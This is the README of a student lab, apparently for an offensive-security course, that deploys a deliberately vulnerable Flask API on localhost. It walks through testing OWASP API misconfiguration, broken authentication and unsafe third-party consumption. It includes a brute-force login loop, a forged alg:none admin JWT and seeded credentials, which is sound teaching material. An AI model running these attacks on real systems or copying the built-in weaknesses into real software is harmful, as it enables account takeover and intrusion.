# Laboratorio vulnerable - Equipo 7 (Ciberseguridad Ofensiva)

API REST propia (Flask) con tres vulnerabilidades deliberadas:
API8:2023 Security Misconfiguration, API2:2023 Broken Authentication
y API10:2023 Unsafe Consumption of APIs, más un microservicio de
terceros simulado para evidenciar API10.

**Solo para uso local. No exponer fuera de 127.0.0.1.**

## Despliegue

```bash
cd laboratorio
docker compose up -d --build
```

Verificar que ambos servicios responden:

```bash
curl http://127.0.0.1:5000/api/users
curl http://127.0.0.1:5001/pricing
```

## Pruebas manuales por vulnerabilidad

### API8:2023 - Security Misconfiguration

```bash
# Endpoint de depuración accesible sin control
curl http://127.0.0.1:5000/api/debug

# CORS permisivo
curl -i http://127.0.0.1:5000/api/users | grep -i access-control

# Error verbose (id no numérico)
curl http://127.0.0.1:5000/api/orders/abc
```

### API2:2023 - Broken Authentication

```bash
# Login válido (genera un JWT firmado normal)
curl -X POST http://127.0.0.1:5000/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"usuario","password":"usuario123"}'

# Sin límite de intentos: repetir N veces con password incorrecta
for i in $(seq 1 20); do
  curl -s -o /dev/null -w "%{http_code}\n" -X POST http://127.0.0.1:5000/api/login \
    -H "Content-Type: application/json" \
    -d '{"username":"admin","password":"incorrecta"}'
done

# Acceso con JWT alg:none (sin firma), fingiendo ser admin
# header {"alg":"none","typ":"JWT"} y payload {"sub":"atacante","role":"admin"}
TOKEN="eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhdGFjYW50ZSIsInJvbGUiOiJhZG1pbiJ9."
curl http://127.0.0.1:5000/api/admin -H "Authorization: Bearer $TOKEN"
```

### API10:2023 - Unsafe Consumption of APIs

```bash
# Respuesta normal del tercero, reflejada por la API objetivo
curl http://127.0.0.1:5000/api/enrich?product_id=1001

# El tercero "comprometido" devuelve una carga manipulada
# y la API objetivo la propaga sin validar ni sanitizar
curl http://127.0.0.1:5000/api/enrich?product_id=1001&inject=1
```

## Notas

- Los puertos solo se publican en 127.0.0.1 (nunca en 0.0.0.0 del host).
- `THIRDPARTY_URL` se inyecta por variable de entorno en docker-compose.yml.
- Las credenciales semilla están en `api/app.py` (USERS): admin/admin123
  y usuario/usuario123.
